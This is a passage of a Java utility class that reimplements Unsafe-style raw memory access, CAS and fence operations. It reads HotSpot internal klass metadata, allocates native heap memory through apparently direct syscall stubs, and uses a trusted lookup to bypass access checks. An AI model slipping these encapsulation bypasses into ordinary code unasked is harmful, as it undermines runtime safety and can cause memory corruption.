                int st = directGetByte(ik + vm.ikInitStateOffset) & 0xFF;
                return st < vm.ikFullyInitializedState;
            }
        }
        return false;
    }

    public static final int directAddressSize()
    {
        if (X64_STUBS_INSTALLED) return 8;
        return SCAFFOLD != null ? SCAFFOLD.addressSize() : 0;
    }

    public static final int directArrayBaseOffset(Class<?> arrayClass)
    {
        if (arrayClass == null || !arrayClass.isArray()) return 0;
        VmLayout vm = VM;
        if (X64_STUBS_INSTALLED && vm != null && vm.klassOffset > 0 && vm.klassLayoutHelperOffset >= 0L)
        {
            long klass = directGetObjLong(arrayClass, (long) vm.klassOffset);
            if (isPlausiblePtr(klass))
            {
                int lh = directGetInt(klass + vm.klassLayoutHelperOffset);
                if (lh < 0)
                {
                    int hdr = (lh >>> 16) & 0xFF;
                    if (hdr >= 8 && hdr <= 64) return hdr;
                }
            }
        }
        return SCAFFOLD != null ? SCAFFOLD.arrayBaseOffset(arrayClass) : 0;
    }

    public static final int directArrayIndexScale(Class<?> arrayClass)
    {
        if (arrayClass == null || !arrayClass.isArray()) return 0;
        VmLayout vm = VM;
        if (X64_STUBS_INSTALLED && vm != null && vm.klassOffset > 0 && vm.klassLayoutHelperOffset >= 0L)
        {
            long klass = directGetObjLong(arrayClass, (long) vm.klassOffset);
            if (isPlausiblePtr(klass))
            {
                int lh = directGetInt(klass + vm.klassLayoutHelperOffset);
                if (lh < 0)
                {
                    int log2 = lh & 0xFF;
                    if (log2 >= 0 && log2 <= 3) return 1 << log2;
                }
            }
        }
        return SCAFFOLD != null ? SCAFFOLD.arrayIndexScale(arrayClass) : 0;
    }

    public static final long directAllocateMemory(long bytes)
    {
        if (bytes <= 0L) return 0L;
        HeapApi heap = HEAP;
        if (heap != null && SYSCALL != null)
        {
            long ptr = invokeNative(heap.rtlAlloc, heap.processHeap, 0L, bytes, 0L);
            if (ptr != 0L)
            {
                DIRECT_HEAP_PTRS.add(Long.valueOf(ptr));
                return ptr;
            }
        }
        return SCAFFOLD != null ? SCAFFOLD.allocateMemory(bytes) : 0L;
    }

    public static final void directFreeMemory(long ptr)
    {
        if (ptr == 0L) return;
        Long key = Long.valueOf(ptr);
        if (DIRECT_HEAP_PTRS.remove(key))
        {
            HeapApi heap = HEAP;
            if (heap != null && SYSCALL != null)
            {
                invokeNative(heap.rtlFree, heap.processHeap, 0L, ptr, 0L);
            }
            return;
        }
        if (PINNED_BUFFERS.remove(key) != null)
        {
            return;
        }
        if (SCAFFOLD != null) SCAFFOLD.freeMemory(ptr);
    }

    public static final void directCopyMemory(Object srcBase, long srcOff, Object dstBase, long dstOff, long bytes)
    {
        if (bytes <= 0L) return;
        if (X64_STUBS_INSTALLED)
        {
            if (srcBase == dstBase && dstOff > srcOff && dstOff < srcOff + bytes)
            {
                long i = bytes;
                while (i >= 8L)
                {
                    i -= 8L;
                    long v = (srcBase == null) ? directGetLong(srcOff + i) : directGetObjLong(srcBase, srcOff + i);
                    if (dstBase == null) directPutLong(dstOff + i, v); else directPutObjLong(dstBase, dstOff + i, v);
                }
                while (i > 0L)
                {
                    i--;
                    byte b = (srcBase == null) ? directGetByte(srcOff + i) : directGetObjByte(srcBase, srcOff + i);
                    if (dstBase == null) directPutByte(dstOff + i, b); else directPutObjByte(dstBase, dstOff + i, b);
                }
                return;
            }
            long i = 0L;
            for (; i + 8L <= bytes; i += 8L)
            {
                long v = (srcBase == null) ? directGetLong(srcOff + i) : directGetObjLong(srcBase, srcOff + i);
                if (dstBase == null) directPutLong(dstOff + i, v); else directPutObjLong(dstBase, dstOff + i, v);
            }
            for (; i < bytes; i++)
            {
                byte b = (srcBase == null) ? directGetByte(srcOff + i) : directGetObjByte(srcBase, srcOff + i);
                if (dstBase == null) directPutByte(dstOff + i, b); else directPutObjByte(dstBase, dstOff + i, b);
            }
            return;
        }
        if (SCAFFOLD != null)
        {
            SCAFFOLD.copyMemory(srcBase, srcOff, dstBase, dstOff, bytes);
        }
    }

    public static final void directSetMemory(long addr, long bytes, byte val)
    {
        if (addr == 0L || bytes <= 0L) return;
        if (X64_STUBS_INSTALLED)
        {
            long pattern = (val & 0xFFL) * 0x0101010101010101L;
            long i = 0L;
            for (; i + 8L <= bytes; i += 8L) directPutLong(addr + i, pattern);
            for (; i < bytes; i++) directPutByte(addr + i, val);
            return;
        }
        if (SCAFFOLD != null) SCAFFOLD.setMemory(addr, bytes, val);
    }

    private static final long resolveFieldOffsetMeta(Class<?> cls, String name, boolean wantStatic)
    {
        VmLayout vm = VM;
        if (!X64_STUBS_INSTALLED || vm == null || !vm.hasFieldMeta() || cls == null || name == null) return -1L;
        long ik = directGetObjLong(cls, (long) vm.klassOffset);
        if (!isPlausiblePtr(ik)) return -1L;
        long fieldsArr = directGetLong(ik + vm.ikFieldsOffset);
        if (!isPlausiblePtr(fieldsArr)) return -1L;
        long dataShorts = directGetInt(fieldsArr) & 0xFFFFFFFFL;
        int jfc = directGetShort(ik + vm.ikJavaFieldsCountOffset) & 0xFFFF;
        long cp = directGetLong(ik + vm.ikConstantsOffset);
        if (!isPlausiblePtr(cp) || jfc <= 0 || jfc > 65535 || vm.fiFieldSlots <= 0) return -1L;
        long maxCount = Math.min((long) jfc, dataShorts / vm.fiFieldSlots);
        long slotStride = (long) vm.fiFieldSlots * 2L;
        long accByteOff = (long) vm.fiAccessFlagsOff * 2L;
        long nameByteOff = (long) vm.fiNameIndexOff * 2L;
        long loByteOff = (long) vm.fiLowPackedOff * 2L;
        long hiByteOff = (long) vm.fiHighPackedOff * 2L;
        int tagMask = (1 << vm.fiTagSize) - 1;
        for (int i = 0; i < maxCount; i++)
        {
            long entry = fieldsArr + 4L + (long) i * slotStride;
            int acc = directGetShort(entry + accByteOff) & 0xFFFF;
            boolean isStatic = (acc & Modifier.STATIC) != 0;
            if (isStatic != wantStatic) continue;
            int ni = directGetShort(entry + nameByteOff) & 0xFFFF;
            if (ni == 0) continue;
            long sym = directGetLong(cp + vm.constantPoolSize + (long) ni * 8L);
            if (!name.equals(readSymbolDirect(sym, vm.symbolLengthOffset, vm.symbolBodyOffset))) continue;
            int lo = directGetShort(entry + loByteOff) & 0xFFFF;
            int hi = directGetShort(entry + hiByteOff) & 0xFFFF;
            int packed = (hi << 16) | lo;
            if ((packed & tagMask) == vm.fiTagOffset)
            {
                return (packed >>> vm.fiTagSize) & 0xFFFFFFFFL;
            }
        }
        return -1L;
    }

    public static final long directObjectFieldOffset(Field f)
    {
        if (f == null) return -1L;
        long off = resolveFieldOffsetMeta(f.getDeclaringClass(), f.getName(), Modifier.isStatic(f.getModifiers()));
        if (off >= 0L) return off;
        return (SCAFFOLD != null && SCAFFOLD.hasFieldOff()) ? SCAFFOLD.objectFieldOffset(f) : -1L;
    }

    public static final long directObjectFieldOffset(Class<?> cls, String name)
    {
        long off = resolveFieldOffsetMeta(cls, name, false);
        if (off >= 0L) return off;
        return (SCAFFOLD != null && SCAFFOLD.hasFieldOff()) ? SCAFFOLD.objectFieldOffset(cls, name) : -1L;
    }

    public static final Object directStaticFieldBase(Field f)
    {
        return f != null ? f.getDeclaringClass() : null;
    }

    public static final long directStaticFieldOffset(Field f)
    {
        if (f == null) return -1L;
        long off = resolveFieldOffsetMeta(f.getDeclaringClass(), f.getName(), true);
        if (off >= 0L) return off;
        return (SCAFFOLD != null && SCAFFOLD.hasFieldOff()) ? SCAFFOLD.staticFieldOffset(f) : -1L;
    }

    private static final VarHandle resolveFieldVarHandle(Field f)
    {
        if (f == null) return null;
        return FIELD_VARHANDLES.computeIfAbsent(f, field -> {
            try { return TRUSTED_LOOKUP.unreflectVarHandle(field); }
            catch (Throwable ignored) { return null; }
        });
    }

    public static final Object directGetReference(Object o, long offset)
    {
        VmLayout vm = VM;
        if (X64_STUBS_INSTALLED && vm != null && o != null && offset >= 0L)
        {
            return directGetObjRefStub(vm, o, offset);
        }
        return (SCAFFOLD != null && SCAFFOLD.hasObjRw()) ? SCAFFOLD.getReference(o, offset) : null;
    }

    public static final Object directGetReferenceVolatile(Object o, long offset)
    {
        return directGetReference(o, offset);
    }

    public static final void directPutReference(Object o, long offset, Object val)
    {
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw()) SCAFFOLD.putReference(o, offset, val);
    }

    public static final void directPutReferenceVolatile(Object o, long offset, Object val)
    {
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            SCAFFOLD.putReference(o, offset, val);
            directFullFence();
        }
    }

    public static final boolean directCasReference(Object o, long offset, Object expected, Object val)
    {
        return (SCAFFOLD != null && SCAFFOLD.hasObjAtomic()) && SCAFFOLD.casReference(o, offset, expected, val);
    }


    public static final Object directGetFieldReference(Object target, Field f)
    {
        if (f == null) return null;
        boolean isStatic = Modifier.isStatic(f.getModifiers());
        long off = isStatic ? directStaticFieldOffset(f) : directObjectFieldOffset(f);
        Object base = isStatic ? directStaticFieldBase(f) : target;
        if (off >= 0L && base != null)
        {
            return directGetReference(base, off);
        }
        return null;
    }


    public static final void directPutFieldReference(Object target, Field f, Object val)
    {
        if (f == null) return;
        if (!Modifier.isFinal(f.getModifiers()))
        {
            VarHandle vh = resolveFieldVarHandle(f);
            if (vh != null)
            {
                if (Modifier.isStatic(f.getModifiers())) vh.set(val); else vh.set(target, val);
                return;
            }
        }
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            if (Modifier.isStatic(f.getModifiers()))
            {
                long off = directStaticFieldOffset(f);
                if (off >= 0L) SCAFFOLD.putReference(directStaticFieldBase(f), off, val);
            } else
            {
                long off = directObjectFieldOffset(f);
                if (off >= 0L) SCAFFOLD.putReference(target, off, val);
            }
        }
    }


    public static final void directPutFieldReferenceVolatile(Object target, Field f, Object val)
    {
        if (f == null) return;
        if (!Modifier.isFinal(f.getModifiers()))
        {
            VarHandle vh = resolveFieldVarHandle(f);
            if (vh != null)
            {
                if (Modifier.isStatic(f.getModifiers())) vh.setVolatile(val); else vh.setVolatile(target, val);
                return;
            }
        }
        if (SCAFFOLD != null && SCAFFOLD.hasObjRw())
        {
            if (Modifier.isStatic(f.getModifiers()))
            {
                long off = directStaticFieldOffset(f);
                if (off >= 0L)
                {
                    SCAFFOLD.putReference(directStaticFieldBase(f), off, val);
                    directFullFence();
                }
            } else
            {
                long off = directObjectFieldOffset(f);
                if (off >= 0L)
                {
                    SCAFFOLD.putReference(target, off, val);
                    directFullFence();
                }
            }
        }
    }


    public static final boolean directCasFieldReference(Object target, Field f, Object expected, Object val)
    {
        if (f == null) return false;
        if (!Modifier.isFinal(f.getModifiers()))
        {
            VarHandle vh = resolveFieldVarHandle(f);
            if (vh != null)
            {
                return Modifier.isStatic(f.getModifiers())
                        ? vh.compareAndSet(expected, val)
                        : vh.compareAndSet(target, expected, val);
            }
        }
        if (SCAFFOLD != null && SCAFFOLD.hasObjAtomic())
        {
            if (Modifier.isStatic(f.getModifiers()))
            {
                long off = directStaticFieldOffset(f);
                return off >= 0L && SCAFFOLD.casReference(directStaticFieldBase(f), off, expected, val);
            }
            long off = directObjectFieldOffset(f);
            return off >= 0L && SCAFFOLD.casReference(target, off, expected, val);
        }
        return false;
    }

    @SuppressWarnings("unchecked")
    public static final <T> T directAllocateInstance(Class<T> cls) throws Exception
    {
        try
        {
            Constructor<?> ctor = SERIAL_CTORS.computeIfAbsent(cls, k -> {
                try
                {
                    Constructor<Object> objCtor = Object.class.getDeclaredConstructor();
                    return sun.reflect.ReflectionFactory.getReflectionFactory()
                            .newConstructorForSerialization(k, objCtor);
                } catch (Throwable t)
                {
                    throw new IllegalStateException(t);
                }
            });
            return (T) ctor.newInstance();
        } catch (Throwable first)
        {
            if (SCAFFOLD != null && SCAFFOLD.hasAllocInst())
            {
                return (T) SCAFFOLD.allocateInstance(cls);
            }
            if (first instanceof Exception) throw (Exception) first;
            throw new IllegalStateException(first);
        }
    }

    public static final void directEnsureClassInitialized(Class<?> cls)
    {
        if (cls == null) return;
        try
        {
            TRUSTED_LOOKUP.ensureInitialized(cls);
            return;
        } catch (Throwable ignored) {}
        if (!cls.isHidden())
        {
            try
            {
                Class.forName(cls.getName(), true, cls.getClassLoader());
                return;
            } catch (Throwable ignored) {}
        }
        if (SCAFFOLD != null) SCAFFOLD.ensureClassInitialized(cls);
    }





    public static final boolean directGetBoolean(long addr)
    {
        return directGetByte(addr) != 0;
    }

    public static final void directPutBoolean(long addr, boolean val)
    {
        directPutByte(addr, val ? (byte) 1 : (byte) 0);
    }

    public static final char directGetChar(long addr)
    {
        return (char) directGetShort(addr);
    }

    public static final void directPutChar(long addr, char val)
    {
        directPutShort(addr, (short) val);
    }

    public static final float directGetFloat(long addr)
    {
        return Float.intBitsToFloat(directGetInt(addr));
    }

    public static final void directPutFloat(long addr, float val)
    {
        directPutInt(addr, Float.floatToRawIntBits(val));
    }

    public static final double directGetDouble(long addr)
    {
        return Double.longBitsToDouble(directGetLong(addr));
    }

    public static final void directPutDouble(long addr, double val)
    {
        directPutLong(addr, Double.doubleToRawLongBits(val));
    }

    public static final void directPutAddress(long addr, long val)
    {
        directPutLong(addr, val);
    }

    public static final char directGetObjChar(Object o, long off)
    {
        return (char) directGetObjShort(o, off);
    }

    public static final void directPutObjChar(Object o, long off, char val)
    {
        directPutObjShort(o, off, (short) val);
    }

    public static final long directGetObjAddress(Object o, long off)
    {
        return directGetObjLong(o, off);
    }

    public static final void directPutObjAddress(Object o, long off, long val)
    {
        directPutObjLong(o, off, val);
    }



    public static final boolean directGetObjBooleanVolatile(Object o, long off)
    {
        return directGetObjByte(o, off) != 0;
    }

    public static final byte directGetObjByteVolatile(Object o, long off)
    {
        return directGetObjByte(o, off);
    }

    public static final void directPutObjByteVolatile(Object o, long off, byte val)
    {
        directPutObjByte(o, off, val);
        directFullFence();
    }

    public static final short directGetObjShortVolatile(Object o, long off)
    {
        return directGetObjShort(o, off);
    }

    public static final void directPutObjShortVolatile(Object o, long off, short val)
    {
        directPutObjShort(o, off, val);
        directFullFence();
    }

    public static final char directGetObjCharVolatile(Object o, long off)
    {
        return (char) directGetObjShort(o, off);
    }

    public static final void directPutObjCharVolatile(Object o, long off, char val)
    {
        directPutObjShort(o, off, (short) val);
        directFullFence();
    }

    public static final void directPutObjLongVolatile(Object o, long off, long val)
    {
        directPutObjLong(o, off, val);
        directFullFence();
    }

    public static final float directGetObjFloatVolatile(Object o, long off)
    {
        return Float.intBitsToFloat(directGetObjIntVolatile(o, off));
    }

    public static final void directPutObjFloatVolatile(Object o, long off, float val)
    {
        directPutObjInt(o, off, Float.floatToRawIntBits(val));
        directFullFence();
    }

    public static final double directGetObjDoubleVolatile(Object o, long off)
    {
        return Double.longBitsToDouble(directGetObjLongVolatile(o, off));
    }

    public static final void directPutObjDoubleVolatile(Object o, long off, double val)
    {
        directPutObjLong(o, off, Double.doubleToRawLongBits(val));
        directFullFence();
    }

    public static final Object directGetReferenceAcquire(Object o, long off) { return directGetReferenceVolatile(o, off); }
    public static final boolean directGetObjBooleanAcquire(Object o, long off) { return directGetObjBooleanVolatile(o, off); }
    public static final byte directGetObjByteAcquire(Object o, long off) { return directGetObjByteVolatile(o, off); }
    public static final short directGetObjShortAcquire(Object o, long off) { return directGetObjShortVolatile(o, off); }
    public static final char directGetObjCharAcquire(Object o, long off) { return directGetObjCharVolatile(o, off); }
    public static final int directGetObjIntAcquire(Object o, long off) { return directGetObjIntVolatile(o, off); }
    public static final long directGetObjLongAcquire(Object o, long off) { return directGetObjLongVolatile(o, off); }
    public static final float directGetObjFloatAcquire(Object o, long off) { return directGetObjFloatVolatile(o, off); }
    public static final double directGetObjDoubleAcquire(Object o, long off) { return directGetObjDoubleVolatile(o, off); }

    public static final void directPutReferenceRelease(Object o, long off, Object val) { directPutReference(o, off, val); }
    public static final void directPutObjBooleanRelease(Object o, long off, boolean val) { directPutObjBoolean(o, off, val); }
    public static final void directPutObjByteRelease(Object o, long off, byte val) { directPutObjByte(o, off, val); }
    public static final void directPutObjShortRelease(Object o, long off, short val) { directPutObjShort(o, off, val); }
    public static final void directPutObjCharRelease(Object o, long off, char val) { directPutObjChar(o, off, val); }
    public static final void directPutObjIntRelease(Object o, long off, int val) { directPutObjInt(o, off, val); }
    public static final void directPutObjLongRelease(Object o, long off, long val) { directPutObjLong(o, off, val); }
    public static final void directPutObjFloatRelease(Object o, long off, float val) { directPutObjFloat(o, off, val); }
    public static final void directPutObjDoubleRelease(Object o, long off, double val) { directPutObjDouble(o, off, val); }

    public static final Object directGetReferenceOpaque(Object o, long off) { return directGetReferenceVolatile(o, off); }
    public static final boolean directGetObjBooleanOpaque(Object o, long off) { return directGetObjBooleanVolatile(o, off); }
    public static final byte directGetObjByteOpaque(Object o, long off) { return directGetObjByteVolatile(o, off); }
    public static final short directGetObjShortOpaque(Object o, long off) { return directGetObjShortVolatile(o, off); }
    public static final char directGetObjCharOpaque(Object o, long off) { return directGetObjCharVolatile(o, off); }
    public static final int directGetObjIntOpaque(Object o, long off) { return directGetObjIntVolatile(o, off); }
    public static final long directGetObjLongOpaque(Object o, long off) { return directGetObjLongVolatile(o, off); }
    public static final float directGetObjFloatOpaque(Object o, long off) { return directGetObjFloatVolatile(o, off); }
    public static final double directGetObjDoubleOpaque(Object o, long off) { return directGetObjDoubleVolatile(o, off); }

    public static final void directPutReferenceOpaque(Object o, long off, Object val) { directPutReference(o, off, val); }
    public static final void directPutObjBooleanOpaque(Object o, long off, boolean val) { directPutObjBoolean(o, off, val); }
    public static final void directPutObjByteOpaque(Object o, long off, byte val) { directPutObjByte(o, off, val); }
    public static final void directPutObjShortOpaque(Object o, long off, short val) { directPutObjShort(o, off, val); }
    public static final void directPutObjCharOpaque(Object o, long off, char val) { directPutObjChar(o, off, val); }
    public static final void directPutObjIntOpaque(Object o, long off, int val) { directPutObjInt(o, off, val); }
    public static final void directPutObjLongOpaque(Object o, long off, long val) { directPutObjLong(o, off, val); }
    public static final void directPutObjFloatOpaque(Object o, long off, float val) { directPutObjFloat(o, off, val); }
    public static final void directPutObjDoubleOpaque(Object o, long off, double val) { directPutObjDouble(o, off, val); }



    public static final void directLoadLoadFence()
    {
        directLoadFence();
    }

    public static final void directStoreStoreFence()
    {
        directStoreFence();
    }

    public static final int directPageSize()
    {
        return 4096;
    }

    public static final boolean directIsBigEndian()
    {
        return ByteOrder.nativeOrder() == ByteOrder.BIG_ENDIAN;
    }

    public static final boolean directUnalignedAccess()
    {
        return true;
    }

    public static final int directDataCacheLineFlushSize()
    {
        return 64;
    }

    public static final long directDataCacheLineAlignDown(long addr)
    {
        return addr & ~63L;
    }

    public static final boolean directIsWritebackEnabled()
    {
        return false;
    }

    public static final void directWritebackMemory(long addr, long length)
    {
        if (addr != 0L && length > 0L)
        {
            directFullFence();
        }
    }

    public static final int directGetLoadAverage(double[] loadavg, int nelems)
    {
        return -1;
    }



    public static final int directCompareAndExchangeInt(long addr, int expected, int val)
    {
        return directCompareAndExchangeObjInt(null, addr, expected, val);
    }

    public static final long directCompareAndExchangeLong(long addr, long expected, long val)
    {
        return directCompareAndExchangeObjLong(null, addr, expected, val);
    }

    public static final int directGetAndSetInt(long addr, int val)
    {
        return directGetAndSetObjInt(null, addr, val);
    }

    public static final byte directCompareAndExchangeObjByte(Object o, long off, byte expected, byte val)
    {
        long wordOff = off & ~3L;
        int shift = ((int) (off & 3L)) << 3;
        int mask = 0xFF << shift;
        int maskedVal = (val & 0xFF) << shift;
        int fullWord = directGetObjIntVolatile(o, wordOff);
        for (;;)
        {
            byte cur = (byte) ((fullWord >>> shift) & 0xFF);
            if (cur != expected) return cur;
            int nextWord = (fullWord & ~mask) | maskedVal;
            int witness = directCompareAndExchangeObjInt(o, wordOff, fullWord, nextWord);
            if (witness == fullWord) return cur;
            fullWord = witness;
        }
    }

    public static final boolean directCasObjByte(Object o, long off, byte expected, byte val)
    {
        return directCompareAndExchangeObjByte(o, off, expected, val) == expected;
    }

    public static final short directCompareAndExchangeObjShort(Object o, long off, short expected, short val)
    {
        if ((off & 3L) == 3L)
        {
            if ((off & 7L) == 7L) throw new IllegalArgumentException("Unaligned short CAS crossing 8-byte boundary");
            long qOff = off & ~7L;
            int qShift = ((int) (off & 7L)) << 3;
            long qMask = 0xFFFFL << qShift;
            long qVal = (val & 0xFFFFL) << qShift;
            long fullQ = directGetObjLongVolatile(o, qOff);
            for (;;)
            {
                short cur = (short) ((fullQ >>> qShift) & 0xFFFFL);
                if (cur != expected) return cur;
                long nextQ = (fullQ & ~qMask) | qVal;
                long witness = directCompareAndExchangeObjLong(o, qOff, fullQ, nextQ);
                if (witness == fullQ) return cur;
                fullQ = witness;
            }
        }
        long wordOff = off & ~3L;
        int shift = ((int) (off & 3L)) << 3;
        int mask = 0xFFFF << shift;
        int maskedVal = (val & 0xFFFF) << shift;
        int fullWord = directGetObjIntVolatile(o, wordOff);
        for (;;)
        {
            short cur = (short) ((fullWord >>> shift) & 0xFFFF);
            if (cur != expected) return cur;
            int nextWord = (fullWord & ~mask) | maskedVal;
            int witness = directCompareAndExchangeObjInt(o, wordOff, fullWord, nextWord);
            if (witness == fullWord) return cur;
            fullWord = witness;
        }
    }

    public static final boolean directCasObjShort(Object o, long off, short expected, short val)
    {
        return directCompareAndExchangeObjShort(o, off, expected, val) == expected;
    }

    public static final char directCompareAndExchangeObjChar(Object o, long off, char expected, char val)
    {
        return (char) directCompareAndExchangeObjShort(o, off, (short) expected, (short) val);
    }

    public static final boolean directCasObjChar(Object o, long off, char expected, char val)
    {
        return directCasObjShort(o, off, (short) expected, (short) val);
    }

    public static final boolean directCompareAndExchangeObjBoolean(Object o, long off, boolean expected, boolean val)
    {
        return directCompareAndExchangeObjByte(o, off, expected ? (byte) 1 : (byte) 0, val ? (byte) 1 : (byte) 0) != 0;
    }

    public static final boolean directCasObjBoolean(Object o, long off, boolean expected, boolean val)
    {
        return directCasObjByte(o, off, expected ? (byte) 1 : (byte) 0, val ? (byte) 1 : (byte) 0);
    }

    public static final float directCompareAndExchangeObjFloat(Object o, long off, float expected, float val)
    {
        return Float.intBitsToFloat(directCompareAndExchangeObjInt(
                o, off, Float.floatToRawIntBits(expected), Float.floatToRawIntBits(val)));
    }

    public static final boolean directCasObjFloat(Object o, long off, float expected, float val)
    {
        return directCasObjInt(o, off, Float.floatToRawIntBits(expected), Float.floatToRawIntBits(val));
    }

    public static final double directCompareAndExchangeObjDouble(Object o, long off, double expected, double val)
    {
        return Double.longBitsToDouble(directCompareAndExchangeObjLong(
                o, off, Double.doubleToRawLongBits(expected), Double.doubleToRawLongBits(val)));
    }

    public static final boolean directCasObjDouble(Object o, long off, double expected, double val)
    {
        return directCasObjLong(o, off, Double.doubleToRawLongBits(expected), Double.doubleToRawLongBits(val));
    }

    public static final Object directCompareAndExchangeReference(Object o, long off, Object expected, Object val)
    {
        for (;;)
        {
            Object cur = directGetReferenceVolatile(o, off);
            if (cur != expected) return cur;
            if (directCasReference(o, off, expected, val)) return expected;
        }
    }

    public static final int directCompareAndExchangeObjIntAcquire(Object o, long off, int expected, int val) { return directCompareAndExchangeObjInt(o, off, expected, val); }
    public static final int directCompareAndExchangeObjIntRelease(Object o, long off, int expected, int val) { return directCompareAndExchangeObjInt(o, off, expected, val); }
    public static final long directCompareAndExchangeObjLongAcquire(Object o, long off, long expected, long val) { return directCompareAndExchangeObjLong(o, off, expected, val); }
    public static final long directCompareAndExchangeObjLongRelease(Object o, long off, long expected, long val) { return directCompareAndExchangeObjLong(o, off, expected, val); }
    public static final byte directCompareAndExchangeObjByteAcquire(Object o, long off, byte expected, byte val) { return directCompareAndExchangeObjByte(o, off, expected, val); }
    public static final byte directCompareAndExchangeObjByteRelease(Object o, long off, byte expected, byte val) { return directCompareAndExchangeObjByte(o, off, expected, val); }
    public static final short directCompareAndExchangeObjShortAcquire(Object o, long off, short expected, short val) { return directCompareAndExchangeObjShort(o, off, expected, val); }
    public static final short directCompareAndExchangeObjShortRelease(Object o, long off, short expected, short val) { return directCompareAndExchangeObjShort(o, off, expected, val); }
    public static final char directCompareAndExchangeObjCharAcquire(Object o, long off, char expected, char val) { return directCompareAndExchangeObjChar(o, off, expected, val); }
    public static final char directCompareAndExchangeObjCharRelease(Object o, long off, char expected, char val) { return directCompareAndExchangeObjChar(o, off, expected, val); }
    public static final boolean directCompareAndExchangeObjBooleanAcquire(Object o, long off, boolean expected, boolean val) { return directCompareAndExchangeObjBoolean(o, off, expected, val); }
    public static final boolean directCompareAndExchangeObjBooleanRelease(Object o, long off, boolean expected, boolean val) { return directCompareAndExchangeObjBoolean(o, off, expected, val); }
    public static final float directCompareAndExchangeObjFloatAcquire(Object o, long off, float expected, float val) { return directCompareAndExchangeObjFloat(o, off, expected, val); }
    public static final float directCompareAndExchangeObjFloatRelease(Object o, long off, float expected, float val) { return directCompareAndExchangeObjFloat(o, off, expected, val); }
    public static final double directCompareAndExchangeObjDoubleAcquire(Object o, long off, double expected, double val) { return directCompareAndExchangeObjDouble(o, off, expected, val); }
    public static final double directCompareAndExchangeObjDoubleRelease(Object o, long off, double expected, double val) { return directCompareAndExchangeObjDouble(o, off, expected, val); }
    public static final Object directCompareAndExchangeReferenceAcquire(Object o, long off, Object expected, Object val) { return directCompareAndExchangeReference(o, off, expected, val); }
    public static final Object directCompareAndExchangeReferenceRelease(Object o, long off, Object expected, Object val) { return directCompareAndExchangeReference(o, off, expected, val); }

    public static final boolean directWeakCasObjInt(Object o, long off, int expected, int val) { return directCasObjInt(o, off, expected, val); }
    public static final boolean directWeakCasObjIntPlain(Object o, long off, int expected, int val) { return directCasObjInt(o, off, expected, val); }
    public static final boolean directWeakCasObjIntAcquire(Object o, long off, int expected, int val) { return directCasObjInt(o, off, expected, val); }
    public static final boolean directWeakCasObjIntRelease(Object o, long off, int expected, int val) { return directCasObjInt(o, off, expected, val); }
    public static final boolean directWeakCasObjLong(Object o, long off, long expected, long val) { return directCasObjLong(o, off, expected, val); }
    public static final boolean directWeakCasObjLongPlain(Object o, long off, long expected, long val) { return directCasObjLong(o, off, expected, val); }
    public static final boolean directWeakCasObjLongAcquire(Object o, long off, long expected, long val) { return directCasObjLong(o, off, expected, val); }
    public static final boolean directWeakCasObjLongRelease(Object o, long off, long expected, long val) { return directCasObjLong(o, off, expected, val); }
    public static final boolean directWeakCasObjByte(Object o, long off, byte expected, byte val) { return directCasObjByte(o, off, expected, val); }
    public static final boolean directWeakCasObjBytePlain(Object o, long off, byte expected, byte val) { return directCasObjByte(o, off, expected, val); }
    public static final boolean directWeakCasObjByteAcquire(Object o, long off, byte expected, byte val) { return directCasObjByte(o, off, expected, val); }
    public static final boolean directWeakCasObjByteRelease(Object o, long off, byte expected, byte val) { return directCasObjByte(o, off, expected, val); }
    public static final boolean directWeakCasObjShort(Object o, long off, short expected, short val) { return directCasObjShort(o, off, expected, val); }
    public static final boolean directWeakCasObjShortPlain(Object o, long off, short expected, short val) { return directCasObjShort(o, off, expected, val); }
    public static final boolean directWeakCasObjShortAcquire(Object o, long off, short expected, short val) { return directCasObjShort(o, off, expected, val); }
    public static final boolean directWeakCasObjShortRelease(Object o, long off, short expected, short val) { return directCasObjShort(o, off, expected, val); }
    public static final boolean directWeakCasObjChar(Object o, long off, char expected, char val) { return directCasObjChar(o, off, expected, val); }
    public static final boolean directWeakCasObjCharPlain(Object o, long off, char expected, char val) { return directCasObjChar(o, off, expected, val); }
    public static final boolean directWeakCasObjCharAcquire(Object o, long off, char expected, char val) { return directCasObjChar(o, off, expected, val); }
    public static final boolean directWeakCasObjCharRelease(Object o, long off, char expected, char val) { return directCasObjChar(o, off, expected, val); }
    public static final boolean directWeakCasObjBoolean(Object o, long off, boolean expected, boolean val) { return directCasObjBoolean(o, off, expected, val); }
    public static final boolean directWeakCasObjBooleanPlain(Object o, long off, boolean expected, boolean val) { return directCasObjBoolean(o, off, expected, val); }
    public static final boolean directWeakCasObjBooleanAcquire(Object o, long off, boolean expected, boolean val) { return directCasObjBoolean(o, off, expected, val); }
    public static final boolean directWeakCasObjBooleanRelease(Object o, long off, boolean expected, boolean val) { return directCasObjBoolean(o, off, expected, val); }
    public static final boolean directWeakCasObjFloat(Object o, long off, float expected, float val) { return directCasObjFloat(o, off, expected, val); }
    public static final boolean directWeakCasObjFloatPlain(Object o, long off, float expected, float val) { return directCasObjFloat(o, off, expected, val); }
    public static final boolean directWeakCasObjFloatAcquire(Object o, long off, float expected, float val) { return directCasObjFloat(o, off, expected, val); }
    public static final boolean directWeakCasObjFloatRelease(Object o, long off, float expected, float val) { return directCasObjFloat(o, off, expected, val); }
    public static final boolean directWeakCasObjDouble(Object o, long off, double expected, double val) { return directCasObjDouble(o, off, expected, val); }
    public static final boolean directWeakCasObjDoublePlain(Object o, long off, double expected, double val) { return directCasObjDouble(o, off, expected, val); }
    public static final boolean directWeakCasObjDoubleAcquire(Object o, long off, double expected, double val) { return directCasObjDouble(o, off, expected, val); }
    public static final boolean directWeakCasObjDoubleRelease(Object o, long off, double expected, double val) { return directCasObjDouble(o, off, expected, val); }
    public static final boolean directWeakCasReference(Object o, long off, Object expected, Object val) { return directCasReference(o, off, expected, val); }
    public static final boolean directWeakCasReferencePlain(Object o, long off, Object expected, Object val) { return directCasReference(o, off, expected, val); }
    public static final boolean directWeakCasReferenceAcquire(Object o, long off, Object expected, Object val) { return directCasReference(o, off, expected, val); }
    public static final boolean directWeakCasReferenceRelease(Object o, long off, Object expected, Object val) { return directCasReference(o, off, expected, val); }



    public static final byte directGetAndSetObjByte(Object o, long off, byte val)
    {
        byte cur;
        do { cur = directGetObjByteVolatile(o, off); } while (!directCasObjByte(o, off, cur, val));
        return cur;
    }

    public static final boolean directGetAndSetObjBoolean(Object o, long off, boolean val)
    {
        return directGetAndSetObjByte(o, off, val ? (byte) 1 : (byte) 0) != 0;
    }

